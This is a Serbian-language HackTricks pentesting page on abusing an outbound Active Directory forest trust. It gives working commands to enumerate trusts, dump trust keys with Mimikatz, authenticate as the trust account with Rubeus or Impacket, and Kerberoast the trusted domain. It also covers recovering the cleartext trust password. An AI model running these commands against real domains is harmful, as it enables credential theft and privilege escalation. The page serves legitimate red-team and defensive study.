# <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Spoljni domen šume – jednosmerno (odlazno) poverenje

{{#include ../../banners/hacktricks-training.md}}

У овом сценарију **ваш домен** **поверава** неке **привилегије** принципалима из **другог домена/шуме**.

## <span class="translation-source-anchor" id="enumeration"></span>Enumeracija

### <span class="translation-source-anchor" id="outbound-trust"></span>Излазно поверење

```bash
# Notice Outbound trust
Get-DomainTrust
SourceName      : root.local
TargetName      : ext.local
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM

# Lets find the current domain group giving permissions to the external domain
Get-DomainForeignGroupMember
GroupDomain             : root.local
GroupName               : External Users
GroupDistinguishedName  : CN=External Users,CN=Users,DC=DOMAIN,DC=LOCAL
MemberDomain            : root.io
MemberName              : S-1-5-21-1028541967-2937615241-1935644758-1115
MemberDistinguishedName : CN=S-1-5-21-1028541967-2937615241-1935644758-1115,CN=ForeignSecurityPrincipals,DC=DOMAIN,DC=LOCAL
## Note how the members aren't from the current domain (ConvertFrom-SID won't work)
```

Ако вам је доступан AD модул, прегледајте и сам **објекат поузданог домена (TDO)** . Тако добијате необрађене податке о поверењу засноване на LDAP-у, који ће вам касније бити потребни да одлучите да ли је лакши пут **злоупотреба FSP-а/групе** или **злоупотреба налога поверења**:

```powershell
# Enumerate the TDO created for the foreign forest/domain
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' -SearchBase "CN=System,$((Get-ADDomain).DistinguishedName)" -Properties trustDirection,trustType,trustAttributes,flatName,securityIdentifier,whenCreated,whenChanged |
  Select Name,flatName,trustDirection,trustType,trustAttributes,securityIdentifier,whenCreated,whenChanged

# Fast trust hygiene check from the outbound side
Get-ADTrust -Identity ext.local -Properties ForestTransitive,SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation
```

Треба и да утврдите где су страним принципалима из `CN=ForeignSecurityPrincipals` заправо додељена права приступа. Уобичајени добици су:

- **Локални администратор** на серверу/DC-у у вашем тренутном домену
- Чланство у **прилагођеној групи домена** која има ACL-ове над корисницима/рачунарима/GPO-овима
- Права за измену **објеката рачунара**, што касније може да омогући [RBCD](resource-based-constrained-delegation.md) ако конфигурација поверења то дозвољава

## <span class="translation-source-anchor" id="trust-account-attack"></span>Напад на налог поверења

Када се успостави једносмерно поверење од домена/шуме **B** ка домену/шуми **A** (**B верује A**), **налог за поверење** за **B** се креира у **A**. Из перспективе излазног поверења домена **A**, ово је корисно јер, ако касније компромитујете **B** (страну која верује), тамо можете да извучете тајну поверења и аутентификујете се назад у **A** као `B$`.<sup>[[1]](#references)</sup>

Кључно је разумети да се лозинка и Kerberos материјал за тај налог поверења могу извући са контролера домена у домену који **верује** помоћу:<sup>[[1]](#references)</sup>

```bash
Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
```

Ово функционише зато што је налог поверења креиран у домену коме се **верује** омогућен принципал који на крају добија основна права обичног корисника домена у том домену. То је често довољно да започнете пописивање LDAP-а, затражите карте и пронађете следећи пут за ескалацију привилегија.<sup>[[1]](#references)</sup>

У сценарију у ком је `ext.local` домен који **верује** , а `root.local` домен коме се **верује** , у домену `root.local` креира се кориснички налог под именом `EXT$`. Извлачењем кључева поверења из домена `ext.local` добијају се акредитиви који се могу користити као `root.local\EXT$` за приступ домену `root.local`:<sup>[[1]](#references)</sup>

```bash
lsadump::trust /patch
```

Затим употребите извучени кључ **RC4** да бисте се аутентификовали као `root.local\EXT$` унутар домена `root.local`:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /user:EXT$ /domain:root.local /rc4:<RC4> /dc:dc.root.local /ptt
```

Затим попишите домен коме се верује као тај принципал, на пример, извођењем Kerberoasting-а над SPN-ом високе вредности у домену `root.local`:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe kerberoast /user:svc_sql /domain:root.local /dc:dc.root.local
```

### <span class="translation-source-anchor" id="from-linux"></span>Из Linux-а

Ако сте дошли до кључа налога поверења **RC4** , исти приступ функционише и из Linux-а помоћу алатке Impacket:

```bash
python getTGT.py -dc-ip dc.root.local root.local/EXT\$ -hashes :<RC4>
export KRB5CCNAME=EXT\$.ccache

# Kerberoast from the trusted domain as the trust account
GetUserSPNs.py -request -k -no-pass -dc-ip dc.root.local root.local/EXT\$ -outputfile root_spns.kerberoast

# Or reduce noise and request only one user
GetUserSPNs.py -request-user svc_sql -k -no-pass -dc-ip dc.root.local root.local/EXT\$
```

Ако **RC4** није прихваћен, користите пронађену **лозинку у чистом тексту** (или изведене кључеве **AES** ) и поновите уобичајене поступке [Over-Pass-the-Hash / Pass-the-Key](over-pass-the-hash-pass-the-key.md) и [Kerberoast](kerberoast.md) са те почетне тачке.

### <span class="translation-source-anchor" id="key-material-gotchas"></span>Замке у вези са кључним материјалом

Немојте мешати **кључеве поверења** и **акредитиве налога поверења**:<sup>[[1]](#references)</sup>

- У једносмерном поверењу, обе стране чувају **TDO**, али стварни **`EXT$` кориснички налог постоји само у домену коме се верује**.
- Тренутна лозинка налога поверења налази се у тајни поверења TDO-а (`NewPassword` / тренутни кључ поверења).
- Кључ поверења **RC4** је најлакши артефакт за поновну употребу помоћу `asktgt` као налога поверења; у подразумеваним конфигурацијама то је обично функционални тип шифровања јер је поље `msDS-SupportedEncryptionTypes` за налог поверења често празно.
- Ако размишљате о **AES кључевима поверења**, имајте на уму да они нису заменљиви са AES кључевима налога поверења јер се соли разликују.

Зато за технику описану на овој страници предност дајте или издвојеном **RC4** материјалу или враћеној **лозинци у отвореном тексту** .<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="gathering-cleartext-trust-password"></span>Прибављање лозинке поверења у отвореном тексту

У претходном току коришћен је хеш поверења уместо **лозинке у отвореном тексту** (коју је такође **издвојио mimikatz**).<sup>[[1]](#references)</sup>

Лозинка у отвореном тексту може се добити конвертовањем излаза \[ CLEAR ] алатке mimikatz из хексадецималног формата и уклањањем нултих бајтова `\x00`:<sup>[[1]](#references)</sup>

![Напад на налог поверења — Прибављање лозинке поверења у отвореном тексту: Лозинка у отвореном тексту може се добити конвертовањем излаза ( CLEAR ) алатке mimikatz из хексадецималног формата и уклањањем нул...](<../../images/image (938).png>)

Понекад, приликом успостављања односа поверења, корисник мора да унесе лозинку за поверење. У овој демонстрацији, кључ је оригинална лозинка поверења и зато је читљива људима. Како се кључ мења (подразумевано на сваких 30 дана), текст лозинке обично престаје да буде читљив људима, али је и даље технички употребљив.<sup>[[1]](#references)</sup>

Лозинка у отвореном тексту може се користити за уобичајену аутентификацију као налог поверења, као алтернатива захтевању TGT-а помоћу Kerberos тајног кључа налога поверења. Овде се из `ext.local` упитује `root.local` о члановима групе `Domain Admins`:<sup>[[1]](#references)</sup>

![Напад на налог поверења — Прибављање лозинке поверења у отвореном тексту: Лозинка у отвореном тексту може се користити за уобичајену аутентификацију као налог поверења, као алтернатива захтевању TGT-а...](<../../images/image (792).png>)

### <span class="translation-source-anchor" id="practical-limitations"></span>Практична ограничења

> [!WARNING]
> Налози поверења су незгодни безбедносни принципали. Интерактивне пријаве као што су **RUNAS / конзола / RDP** овде нису уобичајен начин рада, а покушаји аутентификације помоћу **NTLM** могу да не успеју са статусом `STATUS_NOLOGON_INTERDOMAIN_TRUST_ACCOUNT`. Уместо тога, планирајте **мрежне пријаве помоћу Kerberos-а** (`asktgt`, LDAP, CIFS, Kerberoast).<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="persistence--cleanup-note"></span>Напомена о постојаности / чишћењу

Ако браниоци схвате да је домен који указује поверење компромитован, требало би да промене тајну поверења на **обе стране** помоћу `netdom trust ... /resetOneSide ...`. Из угла оператера, ово је важно јер **ручно ресетовање одмах поништава стари материјал поверења**, док се при уобичајеној промени лозинке поверења током ротације задржавају тренутна и претходна вредност.<sup>[[2]](#references)</sup>

```bash
# Run once from the trusted side
netdom trust root.local /domain:ext.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*

# Run once from the trusting side
netdom trust ext.local /domain:root.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*
```

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [SID филтер као безбедносна граница између домена? (Део 7) – Напад на налог поверења – од домена који указује поверење до домена коме се верује](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-7)
- [2] [Опоравак AD шуме – Ресетовање лозинке поверења](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-trust)

{{#include ../../banners/hacktricks-training.md}}
